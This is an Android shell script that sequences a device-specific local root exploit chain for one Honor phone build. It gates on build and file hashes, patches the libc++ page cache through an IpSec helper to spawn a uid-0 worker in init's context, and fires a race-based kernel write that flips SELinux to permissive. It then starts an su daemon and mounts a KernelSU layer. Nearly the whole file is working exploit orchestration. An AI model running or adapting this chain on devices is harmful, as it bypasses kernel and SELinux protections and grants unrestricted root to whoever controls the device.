#!/system/bin/sh
# Device chain "RMO-NX1_5.4.274-qgki": CVE-2026-43499 (GhostLock) -> DirtyFrag trampoline in the
# libc++ page cache -> uid-0 init-context worker -> CTRL_PERM (enforcing-only flip + SID-preserving
# policy reload).
#
# It runs as the Shizuku UserService (uid 2000, u:r:shell:s0, seccomp off) and does nothing but
# sequence the staged binaries, stopping at the first gate that does not hold. The one kernel write
# is gl_ctrl2_armed's, and it happens AT MOST ONCE per boot: a second fire in a boot whose first
# fire succeeded completed "successfully" and crashed the kernel seconds later.
# On top of the root it starts the su daemon and installs the KernelSU layer for the installed
# manager (me.weishu.kernelsu): bind mounts over two of its libraries, and su on PATH for apps
# (a tmpfs over /product/bin). RAM-only as well. With it, KernelSU modules: /data/adb becomes a
# tmpfs, and what the manager's ksud stages is applied at once (rmo_mod.sh, run by the daemon).
#
# usage: sh chain.sh [home-dir]      (home defaults to /data/local/tmp)
# exit: 0 root verified and KernelSU layer installed | 10 preflight mismatch | 20 hook/worker failed
#       21 fire missed (relaunchable) | 22 already fired this boot | 23 fire did not complete
#       24 su daemon or KernelSU layer failed (root itself is up, through df_file12)
#       30 post-fire verification failed
D=${1:-/data/local/tmp}
export PATH=/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/vendor/xbin

say() { echo "[chain] $*"; }
fail() { echo "[chain] FAIL  $*"; echo "=== chain failed (exit $1): $2 ==="; exit "$1"; }
have() { grep -Eq -- "$1" "$2" 2>/dev/null; }        # extended regex
sha() { sha256sum "$1" 2>/dev/null | cut -d' ' -f1; }
check_hashes() {   # "path=sha256" arguments
  for e in "$@"; do
    p=${e%%=*}; want=${e##*=}
    got=$(sha "$p")
    [ "$got" = "$want" ] || fail 10 "$p sha256 $got, expected $want"
    say "ok    $p"
  done
}

# ---- 0. environment ---------------------------------------------------------
# app_process and the Android tools refuse to start from an empty environment. These are only
# defaults: an inherited value always wins.
: "${ANDROID_DATA:=/data}"; : "${ANDROID_ROOT:=/system}"; : "${EXTERNAL_STORAGE:=/sdcard}"
: "${ANDROID_STORAGE:=/storage}"; : "${TMPDIR:=$D}"; : "${BOOTCLASSPATH:=/apex/com.android.art/javalib/core-oj.jar:/apex/com.android.art/javalib/core-libart.jar:/apex/com.android.art/javalib/okhttp.jar:/apex/com.android.art/javalib/bouncyycastle.jar:/apex/com.android.art/javalib/apache-xml.jar:/system/framework/framework.jar:/system/framework/framework-graphics.jar:/system/framework/ext.jar:/system/framework/telephony-common.jar:/system/framework/voip-common.jar:/system/framework/ims-common.jar:/system/framework/framework-magic.jar:/system/framework/hnTelephony-common.jar:/system/framework/hnIms-common.jar:/system/framework/com.hihonor.nfc.jar:/system/framework/org.ifaa.android.manager.jar:/system/framework/hwperf.jar:/system/framework/hncustmagic.jar:/system/framework/hncustframework.jar:/system/framework/servicehost.jar:/system/framework/hwcustIms-common.jar:/system/framework/hwcustTelephony-common.jar:/system/framework/hwIAwareAL.jar:/apex/com.android.i18n/javalib/core-icu4j.jar:/apex/com.android.adservices/javalib/framework-adservices.jar:/apex/com.android.adservices/javalib/framework-sdksandbox.jar:/apex/com.android.appsearch/javalib/framework-appsearch.jar:/apex/com.android.btservices/javalib/framework-bluetooth.jar:/apex/com.android.conscrypt/javalib/conscrypt.jar:/apex/com.android.ipsec/javalib/android.net.ipsec.ike.jar:/apex/com.android.media/javalib/updatable-media.jar:/apex/com.android.mediaprovider/javalib/framework-mediaprovider.jar:/apex/com.android.mediaprovider/javalib/framework-pdf.jar:/apex/com.android.mediaprovider/javalib/framework-photopicker.jar:/apex/com.android.ondevicepersonalization/javalib/framework-ondevicepersonalization.jar:/apex/com.android.os.statsd/javalib/framework-statsd.jar:/apex/com.android.permission/javalib/framework-permission.jar:/apex/com.android.permission/javalib/framework-permission-s.jar:/apex/com.android.scheduling/javalib/framework-scheduling.jar:/apex/com.android.sdkext/javalib/framework-sdkextensions.jar:/apex/com.android.tethering/javalib/framework-connectivity.jar:/apex/com.android.tethering/javalib/framework-connectivity-t.jar:/apex/com.android.tethering/javalib/framework-tethering.jar:/apex/com.android.uwb/javalib/framework-uwb.jar:/apex/com.android.wifi/javalib/framework-wifi.jar:/com.hihonor.hnextservices/javalib/framework-hnextservices.jar}"
export ANDROID_DATA ANDROID_ROOT EXTERNAL_STORAGE ANDROID_STORAGE TMPDIR BOOTCLASSPATH

# ---- 1. preflight: this build only, byte for byte ---------------------------
# The trampoline lands at fixed file offsets of libc++.so and the bundled policy is the one this
# exact build compiles at boot, so a mismatch here means "other device", not "try anyway".
EXP_FP='HONOR/RMO-NX1/HNRMO-Q:13/HONORRMO-N21/7.1.0.337C185E7R2P4:user/release-keys'
EXP_UNAME='5.4.274-qgki-g6bced53b6b8b'
say "chain RMO-NX1_5.4.274-qgki on $D as uid=$(id -u) $(cat /proc/self/attr/current 2>/dev/null)"
fp=$(getprop ro.build.fingerprint)
[ "$fp" = "$EXP_FP" ] || fail 10 "build fingerprint '$fp', this chain is for '$EXP_FP'"
kr=$(uname -r)
[ "$kr" = "$EXP_UNAME" ] || fail 10 "kernel '$kr', this chain is for '$EXP_UNAME'"
say "ok    fingerprint + kernel"
# libc++.so is read through the page cache, so its hash also tells whether this boot already
# carries the DirtyFrag trampoline (written by step 3; RAM-only, gone after reboot).
libcxx=$(sha /system/lib64/libc++.so)
case "$libcxx" in
  b0f265a92dd13a5a13c129fb729d0b76069e905f09116c6f73fd22acd2d4f023) say "ok    /system/lib64/libc++.so (pristine)" ;;
  81753badef903bfa102cfec9a3b39e46b9e7b02921983009680393f857c3f80f) say "ok    /system/lib64/libc++.so (trampoline already installed in this boot)" ;;
  *) fail 10 "/system/lib64/libc++.so sha256 $libcxx is neither the pristine nor the hooked build" ;;
esac
check_hashes \
  "/system/etc/selinux/plat_sepolicy.cil=d5431ccae3e9311086dcceed5f1575720736964ff76e492614115529e65f7c50" \
  "/system/etc/selinux/mapping/30.0.cil=9b21eb7bd55db58429837f1ec3974219b22d8d17aa66f3182714538bdf32725d" \
  "/system_ext/etc/selinux/system_ext_sepolicy.cil=42815eb3c5d1ad5375231667ce5f806be7eb9ad34251a92fe49844e0e295b8ee" \
  "/product/etc/selinux/product_sepolicy.cil=1eaaa16e41095981c04cd5c766baa6ab368a33eb54d070cfefc17da2b8feeb8f" \
  "/vendor/etc/selinux/vendor_sepolicy.cil=4655ff23d00937f9532a2051641c664d6cc61ec8f3578aaa03ef8ee823061b7f" \
  "/vendor/etc/selinux/plat_pub_versioned.cil=6ff90d7f6020436640a52a9f5073edfc60e24f04d1705334f2106d226563c51d"
check_hashes \
  "$D/gl_ctrl2_armed=4bd3dec67ffdb17edb19d78dec283271fc312059cf52a7cf9add9427b2715cd4" \
  "$D/df_connect12=3e06dd2671686e56ef4a0c175ed3ac61a31656ccadfcc8360d1cc6dfeb816f45" \
  "$D/df_file12=3051b2d8db825ab18c8810b02864cc15f8599b34fe1bc8a6ffad522334a66e3d" \
  "$D/df_patch=39da0987ccad0b1e9a5ad0272f68f2a0a74760f04e310d6d2dd67a64621a54e9" \
  "$D/patch12.jar=de606727d51d5e29b737f2a74167f682b38f51941c59fecb84278505e412d68c" \
  "$D/tr_shell_full.bin=def4d41b34c6b031ab242cbc17dcff4660618695f05c4695caaeecf529bfdcfb" \
  "$D/policy_rt.bin=12d1d32c24c5f57abf45e77f4cd927481fd04cfb70892d2df16c51b0e4766b4a"
# The su daemon, the KernelSU layer and what applies the modules run as root on top of it:
# gated the same way.
check_hashes \
  "$D/rmo_su=b3c191a556e607804a54abc3b384439db8d045a4aeb7dd849c0218e3e0c65872" \
  "$D/libkshim.so=23ffab332785b2af0959204ce69d2df67296e700ba78e5c33ae2571318a2de8b" \
  "$D/libkernelsu-ksu.so=bd53210ea7f563e92f62832990c23bc1459067a1eee7c1864de5f8b8b658f2cb" \
  "$D/ksu_install.sh=5175f8836c5e8b91b2e95e4471a5a8b68c769515b26bce262b06cf6acc7bd768" \
  "$D/rmo_mod.sh=92c04527f53032120dbfa771a9f8a39e77315888faeecd24180b3bd70b0b9334"

# ---- 2. state: this chain fires once per boot --------------------------------
BOOT_ID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
MARK="$D/.rmo_nx1_fired"          # one line: "<boot_id> <epoch>", written the moment the fire lands
fired_this_boot() { [ -f "$MARK" ] && [ "$(cut -d' ' -f1 "$MARK" 2>/dev/null)" = "$BOOT_ID" ]; }
worker_byte() { "$D/df_connect12" 2>/dev/null | tail -n 1; }   # "enforce_byte=49 (0=PERMISSIVE)"
settings put global low_power 0   # battery saver re-enables on every boot and slows the race

# ---- verification: every claim re-checked, from here and from the root worker --
verify_log() {      # what the exploit and its repair script reported, in this boot's own log
  L="$D/gl_permA.out"
  [ -f "$L" ] || { say "state: no fire log for this boot; checking the live state only"; return 0; }
  # The exploit relays the repair script's output with a "PERM-SHELL: " prefix per read chunk,
  # not per line, so the markers are matched anywhere in a line.
  need() { have "$1" "$L" || fail 30 "$2"; }
  need "^ARMED FIRE: .*sched ret=0" "exploit did not report a clean fire"
  need "ARMED gate PASS ; sched fired=1" "exploit gate did not pass"
  need "WDT_RC=0" "hangdetect watchdog not disabled"
  need "LOAD_RC=0" "policy reload failed"
  need "CRQ_RC=0" "checkreqprot restore failed"
  need "INIT_CTX=\[u:r:init:s0\]" "init is not u:r:init:s0 (SID table lost)"
  need "uid=0\(root\)" "worker shell is not uid 0"
  need "SS_ALIVE" "system_server died during the fire"
  say "ok    fire + reload markers"
}
verify_live() {     # the system as it is now
  [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "0" ] || fail 30 "kernel is still enforcing"
  [ "$(pidof system_server)" = "$SS_PRE" ] || fail 30 "system_server pid changed ($SS_PRE -> $(pidof system_server))"
  say "ok    kernel permissive, system_server $SS_PRE untouched"
  # The fire transiently switches four policy capabilities on; only the completed reload restores
  # the stock set, so this is the proof that it ran through the SID-preserving branch.
  caps=$(for f in /sys/fs/selinux/policy_capabilities/*; do echo "$(basename "$f")=$(cat "$f" 2>/dev/null)"; done | sort | tr '\n' ' ')
  [ "$caps" = "always_check_network=0 cgroup_seclabel=0 extended_socket_class=1 network_peer_controls=1 nnp_nosuid_transition=1 open_perms=1 " ] \
    || fail 30 "policy capabilities are not stock: $caps"
  [ "$(cat /sys/fs/selinux/checkreqprot 2>/dev/null)" = "0" ] || fail 30 "checkreqprot is not 0"
  say "ok    policy capabilities stock"
  case "$(worker_byte)" in *enforce_byte=48*) ;; *) fail 30 "worker check: $(worker_byte)" ;; esac
  say "ok    root worker alive"
  cat > "$D/.rmo_rootcheck.sh" <<'EOF'
export PATH=/system/bin:/system/xbin
echo "uid=$(id -u) sid=$(cat /proc/$$/attr/current) init=$(cat /proc/1/attr/current) system_server=$(cat /proc/$(pidof system_server)/attr/current) enf=$(cat /sys/fs/selinux/enforce) caps=$(grep CapEff /proc/self/status | cut -f2)"
EOF
  DF_IDLE_MS=5000 "$D/df_file12" "$D/.rmo_rootcheck.sh" > "$D/.rmo_rootcheck.out" 2>&1
  rc=$?
  say "root: $(tr '\n' ' ' < "$D/.rmo_rootcheck.out")"
  [ $rc -eq 0 ] || fail 30 "root worker check exit $rc"
  have "uid=0 sid=u:r:init:s0 init=u:r:init:s0 system_server=u:r:system_server:s0 enf=0" "$D/.rmo_rootcheck.out" \
    || fail 30 "root worker check mismatch"
  say "PASS  uid 0 in the init context, SELinux permissive, SIDs intact; RAM-only until reboot"
}

# A chain that already ran in this boot is only verified again; the kernel write never repeats.
rooted=0
if [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "0" ]; then
  case "$(worker_byte)" in
    enforce_byte=48*) say "state: already Permissive with a live worker in this boot; verifying only"
                      SS_PRE=$(pidof system_server); rooted=1 ;;
    *)  fail 22 "kernel is Permissive but the root worker is gone; reboot and run again" ;;
  esac
else
  fired_this_boot && fail 22 "already fired in this boot ($BOOT_ID) and the kernel is Enforcing again; reboot before running"
fi

if [ $rooted -eq 0 ]; then
# ---- 3. hook: DirtyFrag trampoline + uid-0 worker -----------------------------
run_hook() {
  rm -f "$D/df_plan.txt" "$D/ipsec.out"
  say "hook: patching the libc++ page cache through IpSec"
  ( cd "$D" && timeout -s KILL 90 env CLASSPATH="$D/patch12.jar" /system/bin/app_process /system/bin IpSecPatch12 ) > "$D/ipsec.out" 2>&1
  rc=$?
  sed 's/^/[ipsec] /' "$D/ipsec.out"
  [ $rc -eq 0 ] || fail 20 "IpSecPatch12 exit $rc"
  have "child rc=0" "$D/ipsec.out" || fail 20 "df_patch failed"
  have "orphan trigger sent" "$D/ipsec.out" || fail 20 "no orphan trigger"
  i=0
  while [ $i -lt 30 ]; do
    out=$(worker_byte)
    case "$out" in
      enforce_byte=*) say "worker: $out (uid-0 init-context worker listening on @trGcred)"; return 0 ;;
    esac
    sleep 1; i=$((i+1))
  done
  fail 20 "worker did not appear on @trGcred"
}
case "$(worker_byte)" in
  enforce_byte=*) say "state: worker already present in this boot, no fire yet; skipping the hook" ;;
  *) run_hook ;;
esac

# ---- 4. fire: CTRL_PERM, once -----------------------------------------------
# A high load average widens the race window; wait briefly for the boot storm to pass.
i=0
while [ "$(cut -d. -f1 /proc/loadavg)" -gt 20 ] && [ $i -lt 90 ]; do sleep 3; i=$((i+3)); done
say "state: uptime $(cut -d' ' -f1 /proc/uptime)s load $(cut -d' ' -f1-3 /proc/loadavg) perf=$(getprop persist.sys.performance)"

run_fire() {      # 0 = repair finished, 1 = nothing fired (relaunchable), 2 = gate failed, 3 = timeout
  rm -f "$D/gl_permA.out"
  cat "$D/policy_rt.bin" > /dev/null      # warm the page cache for the post-fire reload
  # The exploit parks forever once fired, so the launcher must not hold any of the caller's
  # streams: the redirections go on the subshell itself.
  ( cd "$D" && CTRL_PERM=1 HOLD_LOOP=1 setsid /system/bin/sh -c "exec $D/gl_ctrl2_armed > $D/gl_permA.out 2>&1 < /dev/null" ) </dev/null >/dev/null 2>&1 &
  i=0
  while [ $i -lt 150 ]; do
    if have "^ARMED FIRE: .*sched ret=0" "$D/gl_permA.out"; then
      # From here on: no second fire in this boot. A marker left by an earlier boot is
      # replaced, not kept: kept, it answers "not this boot" for every boot to come.
      [ "$(cut -d' ' -f1 "$MARK" 2>/dev/null)" = "$BOOT_ID" ] || echo "$BOOT_ID $(date +%s)" > "$MARK"
    fi
    if have "PERM repair: eof" "$D/gl_permA.out"; then return 0; fi
    if have "never observed|did not return|ABORT" "$D/gl_permA.out"; then return 1; fi
    if have "ARMED gate FAIL" "$D/gl_permA.out"; then return 2; fi
    sleep 1; i=$((i+1))
  done
  return 3
}

SS_PRE=$(pidof system_server)
attempt=1
while :; do
  say "fire: attempt $attempt, gl_ctrl2_armed CTRL_PERM=1 HOLD_LOOP=1 (system_server $SS_PRE)"
  run_fire; verdict=$?
  case $verdict in
    0) break ;;
    1) grep -E "ARMED|STOP|ABORT|COW|slide" "$D/gl_permA.out" | sed 's/^/[fire] /'
       [ $attempt -lt 3 ] || fail 21 "race missed $attempt times, nothing was written; run again"
       say "fire: timing miss (waiter never reached D); relaunching"
       sleep 5; attempt=$((attempt+1)) ;;
    2) grep -E "ARMED|GATE|STAGES|slide" "$D/gl_permA.out" | sed 's/^/[fire] /'
       fail 23 "exploit gate failed; see gl_permA.out" ;;
    *) fail 23 "no result within 150s" ;;
  esac
done
sed -n '/^ARMED FIRE:/p;/^GATE:/p;/^OUTPUT/p;/ARMED gate/p;/^PERM repair: script sent/,/^PERM repair: eof/p' "$D/gl_permA.out" | sed 's/^/[fire] /'
fi

# ---- 5. verify --------------------------------------------------------------
verify_log
verify_live

# ---- 6. su daemon: root for other processes, for the rest of this boot --------
# Started from the worker, so it is uid 0 with init's label; apps need their uid allowed
# (rmo_su --allow UID). Its failure does not undo the root, which df_file12 keeps serving.
start_su_daemon() {
  if "$D/rmo_su" ping >/dev/null 2>&1; then say "su: daemon already running"; return 0; fi
  cat > "$D/.rmo_su_start.sh" <<EOF
export PATH=$PATH
setsid $D/rmo_su daemon </dev/null >/dev/null 2>&1 &
EOF
  DF_IDLE_MS=2000 "$D/df_file12" "$D/.rmo_su_start.sh" >/dev/null 2>&1
  i=0
  while [ $i -lt 20 ]; do
    if "$D/rmo_su" ping >/dev/null 2>&1; then
      say "su: root daemon running ($D/rmo_su; allow an app with: $D/rmo_su --allow <uid>)"
      return 0
    fi
    sleep 0.25; i=$((i+1))
  done
  say "su: WARNING the daemon did not come up"
  return 1
}
start_su_daemon || fail 24 "the su daemon did not come up; root itself is available through $D/df_file12"

# ---- 7. KernelSU layer: the installed manager gets its "kernel" -----------------
# Bind mounts over me.weishu.kernelsu's own libkernelsu.so and libksud.so, done by the
# worker like the daemon, and then su on PATH: a tmpfs over /product/bin. RAM-only like
# the rest; its failure takes nothing away from the root. It takes as long as it takes to
# stop and start a manager that was running.
DF_IDLE_MS=20000 "$D/df_file12" "$D/ksu_install.sh" > "$D/.ksu_install.out" 2>&1
rc=$?
[ -s "$D/.ksu_install.out" ] && cat "$D/.ksu_install.out"
[ $rc -eq 0 ] || fail 24 "ksu_install.sh exit $rc; root and the su daemon are up, the KernelSU layer is not complete"
echo "=== chain complete: root through $D/df_file12 and $D/rmo_su; KernelSU layer installed for me.weishu.kernelsu; su on PATH; modules in RAM ==="
exit 0
